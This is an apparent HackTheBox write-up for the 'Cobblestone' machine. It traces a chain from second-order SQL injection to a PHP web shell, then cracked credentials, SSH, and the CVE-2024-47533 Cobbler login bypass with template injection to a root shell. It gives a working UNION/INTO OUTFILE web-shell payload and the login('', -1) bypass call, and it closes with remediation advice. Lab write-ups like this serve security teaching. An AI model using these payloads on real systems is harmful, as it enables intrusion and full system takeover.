---
id: "HTB-2026-COBBLESTONE"
title: "HTB Cobblestone Writeup: Cobbler RCE (Insane Linux)"
seoTitle: "HTB Cobblestone Writeup: Cobbler RCE"
seoDescription: "HTB Cobblestone (cobblestone.htb) writeup, Insane Linux: second-order SQLi to a web shell, DB credentials for SSH, then Cobbler CVE-2024-47533 to root."
excerpt: "HTB Cobblestone (cobblestone.htb) writeup, Insane Linux: second-order SQLi to a web shell, DB credentials for SSH, then Cobbler CVE-2024-47533 to root."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-08-15"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "INSANE", "SQLI", "COBBLER", "CVE-2024-47533"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "INSANE"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

The chain recorded in the lab notes is **second-order SQL injection on `vote.cobblestone.htb` → `INTO OUTFILE` PHP web shell as `www-data` → database credentials → cracked `cobble` password → SSH → Cobbler XMLRPC on localhost → CVE-2024-47533 auth bypass and Cheetah template injection → root**. Other public solutions reach a web shell through stored XSS and Twig SSTI instead; that is a different foothold and is not used here.

`cobblestone.htb`, `vote.cobblestone.htb`, and related names are the lab hostnames. Database passwords, cracked account passwords, and flags are placeholders.

## Confirm the surface

```text
22/tcp open  ssh     OpenSSH 9.2p1 Debian
80/tcp open  http    Apache httpd 2.4.62
```

HTTP redirects to `cobblestone.htb`. The main index source lists sibling names including `vote`, `deploy`, and `mc`. Add them to the workstation hosts file before treating failures as application bugs.

`vote.cobblestone.htb` is the injection surface used in the notes. `deploy.cobblestone.htb` is a static team page (useful for name wordlists, not for this path).

## Why suggest/details is a file write

Suggestions submitted to `POST /suggest.php` store a `url` that is later interpolated into a query when `GET /details.php?id=N` renders the row. A single quote in `url` produces HTTP 500 on details: classic second-order SQL injection. The notes enumerate five columns and confirm MySQL `FILE` privilege with an empty `secure_file_priv`, which means `INTO OUTFILE` can write anywhere the database user may create files.

Writing a minimal web shell into the vote document root:

```sql
' UNION SELECT 1,2,3,"<?php system($_GET['cmd']); ?>",5 INTO OUTFILE '/var/www/vote/shell.php'-- -
```

Requesting `http://vote.cobblestone.htb/shell.php?cmd=id` should run as the web user. The notes escalate that to a reverse shell and a PTY as `www-data`. Prove the identity with `id` before treating later file reads as that user.

## Database credentials to `cobble`

From the web shell, read the main site’s database connector (notes: `/var/www/html/db/connection.php`). It yields a MySQL user and password for database `cobblestone`. Dumping `users` returns SHA-256 password hashes for `admin` and `cobble`. Offline cracking recovers `<COBBLE_PASSWORD>` for `cobble`.

```bash
ssh cobble@cobblestone.htb
```

The notes land in **rbash**. Treat escape rabbit holes as optional; the path forward is local service discovery. `ss -ntlp` shows MariaDB on 3306 and **Cobbler’s XMLRPC API on `127.0.0.1:25151`**. Forward it:

```bash
ssh cobble@cobblestone.htb -L 25151:127.0.0.1:25151
```

A `version` XMLRPC call returns **Cobbler 3.3.6**.

## Why Cobbler login becomes root

CVE-2024-47533 describes an authentication bypass in Cobbler’s `login()`: an empty username with password `-1` returns a valid administrative token. With that token the notes write a Kickstart/autoinstall template containing a Cheetah payload that calls `os.system` for a reverse shell, attach it to a profile, and trigger rendering with `generate_profile_autoinstall`. Cobbler runs as root, so the rendered template’s side effects are root.

A minimal client shape (placeholders only):

```python
import xmlrpc.client
s = xmlrpc.client.ServerProxy("http://127.0.0.1:25151")
t = s.login("", -1)  # CVE-2024-47533
# write_autoinstall_template + profile wiring + generate_profile_autoinstall
```

A listener receives a shell with uid 0. The notes also record the user flag under `/home/john/user.txt` along this path; do not invent an extra pivot if a readable path already yields it. Public writeups demonstrate alternate Cobbler abuses (default credentials, other template sinks); once the auth-bypass + template path works, those are unnecessary.

## Remediation and checks

Parameterized queries on every read of stored suggestion fields; disable `FILE` for the web database role and set a non-empty `secure_file_priv`. Hash passwords with a slow KDF, not raw SHA-256. Do not expose Cobbler XMLRPC on localhost without authentication that rejects the `-1` bypass; upgrade past fixed releases for CVE-2024-47533; avoid rendering attacker-influenced Cheetah/Kickstart content as root.

A retest should reject quote payloads without 500s or outfile writes, refuse SSH with the old cobble password, and deny `login("", -1)` on a patched Cobbler.

## References

- Lab notes: `rstride/htb` `box/linux/insane/cobblestone/`
- [0xdf — HTB: Cobblestone](https://0xdf.gitlab.io/2026/08/15/htb-cobblestone.html) (retirement date 15 Aug 2026; alternate XSS/Twig foothold and Cobbler detail)
- CVE-2024-47533 (Cobbler authentication bypass)
